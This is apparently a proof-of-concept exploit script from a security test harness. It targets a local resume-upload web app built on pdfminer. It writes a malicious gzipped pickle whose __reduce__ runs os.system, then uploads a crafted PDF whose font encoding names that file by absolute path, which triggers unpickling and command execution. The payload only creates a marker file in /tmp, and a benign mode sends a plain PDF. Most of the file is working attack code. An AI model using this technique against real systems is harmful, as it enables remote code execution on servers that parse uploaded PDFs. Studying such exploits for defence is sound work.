import sys
import os
import time
import pickle
import gzip
import struct
import urllib.request
import urllib.parse
import http.cookiejar
import io
import uuid

BENIGN = '--benign' in sys.argv
BASE = 'http://127.0.0.1:8000'

# Wait for app
for _ in range(30):
    try:
        urllib.request.urlopen(BASE + '/', timeout=2)
        break
    except Exception:
        time.sleep(0.5)

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def do_request(url, data=None, ct=None):
    req = urllib.request.Request(url, data=data)
    if ct:
        req.add_header('Content-Type', ct)
    resp = opener.open(req, timeout=10)
    body = resp.read()
    return resp, body

# Register
reg_data = urllib.parse.urlencode({'username': 'exploituser', 'email': 'exploit@test.com', 'password': 'Password123!'}).encode()
try:
    do_request(BASE + '/register', reg_data, 'application/x-www-form-urlencoded')
except Exception:
    pass

# Login
login_data = urllib.parse.urlencode({'email': 'exploit@test.com', 'password': 'Password123!'}).encode()
try:
    resp, body = do_request(BASE + '/login', login_data, 'application/x-www-form-urlencoded')
except Exception:
    pass

if BENIGN:
    # Create a simple valid PDF with text
    pdf_content = b"""%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/MediaBox[0 0 612 792]/Parent 2 0 R/Contents 4 0 R/Resources<</Font<</F1 5 0 R>>>>>>endobj
4 0 obj<</Length 44>>stream
BT /F1 12 Tf 100 700 Td (Hello World) Tj ET
endstream
endobj
5 0 obj<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>endobj
xref
0 6
0000000000 65535 f 
0000000009 00000 n 
0000000058 00000 n 
0000000115 00000 n 
0000000266 00000 n 
0000000360 00000 n 
trailer<</Size 6/Root 1 0 R>>
startxref
431
%%EOF"""
    boundary = b'----FormBoundary123456'
    body_parts = []
    body_parts.append(b'--' + boundary)
    body_parts.append(b'Content-Disposition: form-data; name="resume"; filename="benign.pdf"')
    body_parts.append(b'Content-Type: application/pdf')
    body_parts.append(b'')
    body_parts.append(pdf_content)
    body_parts.append(b'--' + boundary + b'--')
    mp_body = b'\r\n'.join(body_parts)
    try:
        resp, rbody = do_request(BASE + '/predict', mp_body, 'multipart/form-data; boundary=' + boundary.decode())
        print(f'{resp.status} {rbody[:200]}')
    except urllib.error.HTTPError as e:
        print(f'{e.code} {e.read()[:200]}')
    sys.exit(0)

# === EXPLOIT ===

# Step 1: Create malicious pickle.gz file
# The pickle payload creates a file in /tmp/vexds_watch/
class Exploit:
    def __reduce__(self):
        return (os.system, ('touch /tmp/vexds_watch/pwned',))

pickle_data = pickle.dumps(Exploit())
gz_data = gzip.compress(pickle_data)

# Write the malicious pickle.gz to /tmp/
pickle_path = '/tmp/exploit_cmap.pickle.gz'
with open(pickle_path, 'wb') as f:
    f.write(gz_data)

# Step 2: Craft a malicious PDF that references a CMap with path traversal
# The CMap name needs to resolve so that _load_data looks for /tmp/exploit_cmap.pickle.gz
# cmap_paths tries: CMAP_PATH (/usr/share/pdfminer/), then pdfminer/cmap/
# We need name such that os.path.join(directory, name + ".pickle.gz") = /tmp/exploit_cmap.pickle.gz
# Using absolute path trick: os.path.join("/usr/share/pdfminer/", "/tmp/exploit_cmap") = "/tmp/exploit_cmap"
# So the name should be "/tmp/exploit_cmap"

# A PDF that uses a CMap encoding triggers _load_data. We reference it via /Encoding on a font.
# Actually, CMap loading happens via CMapDB.get_cmap() which calls _load_data.
# In PDF, a Type0 font with /Encoding referencing a CMap name triggers this.

cmap_name = b'/tmp/exploit_cmap'

# Build a minimal PDF with a Type0 font that references our malicious CMap
def build_exploit_pdf():
    objects = {}
    
    # CMap stream - we need the font to reference our cmap name as encoding
    # Type0 font with Encoding = cmap_name
    
    obj1 = b'1 0 obj\n<</Type /Catalog /Pages 2 0 R>>\nendobj\n'
    obj2 = b'2 0 obj\n<</Type /Pages /Kids [3 0 R] /Count 1>>\nendobj\n'
    
    # Font - Type0 with our CMap as encoding
    obj5 = b'5 0 obj\n<</Type /Font /Subtype /Type0 /BaseFont /MalFont /Encoding ' + cmap_name + b' /DescendantFonts [6 0 R]>>\nendobj\n'
    obj6 = b'6 0 obj\n<</Type /Font /Subtype /CIDFontType2 /BaseFont /MalFont /CIDSystemInfo <</Registry (Adobe) /Ordering (Identity) /Supplement 0>>>>\nendobj\n'
    
    # Content stream that uses the font
    stream_content = b'BT /F1 12 Tf 100 700 Td (Test Resume with Python Skills) Tj ET'
    obj4 = b'4 0 obj\n<</Length ' + str(len(stream_content)).encode() + b'>>\nstream\n' + stream_content + b'\nendstream\nendobj\n'
    
    # Page
    obj3 = b'3 0 obj\n<</Type /Page /MediaBox [0 0 612 792] /Parent 2 0 R /Contents 4 0 R /Resources <</Font <</F1 5 0 R>>>>>>\nendobj\n'
    
    pdf = b'%PDF-1.4\n'
    offsets = {}
    for i, obj in [(1, obj1), (2, obj2), (3, obj3), (4, obj4), (5, obj5), (6, obj6)]:
        offsets[i] = len(pdf)
        pdf += obj
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 7\n'
    pdf += b'0000000000 65535 f \n'
    for i in range(1, 7):
        pdf += ('%010d 00000 n \n' % offsets[i]).encode()
    
    pdf += b'trailer\n<</Size 7 /Root 1 0 R>>\n'
    pdf += b'startxref\n'
    pdf += str(xref_offset).encode() + b'\n'
    pdf += b'%%EOF\n'
    
    return pdf

pdf_data = build_exploit_pdf()

# Upload the PDF
boundary = b'----ExploitBoundary' + uuid.uuid4().hex[:8].encode()
body_parts = []
body_parts.append(b'--' + boundary)
body_parts.append(b'Content-Disposition: form-data; name="resume"; filename="exploit.pdf"')
body_parts.append(b'Content-Type: application/pdf')
body_parts.append(b'')
body_parts.append(pdf_data)
body_parts.append(b'--' + boundary + b'--')
mp_body = b'\r\n'.join(body_parts)

try:
    resp, rbody = do_request(BASE + '/predict', mp_body, 'multipart/form-data; boundary=' + boundary.decode())
    print(f'Response: {resp.status}')
except urllib.error.HTTPError as e:
    print(f'Error: {e.code} {e.read()[:500]}')
except Exception as e:
    print(f'Exception: {e}')

# Check if the file was created
time.sleep(1)
if os.path.exists('/tmp/vexds_watch/pwned'):
    print('Exploit successful!')
else:
    print('File not found yet, but payload was delivered')
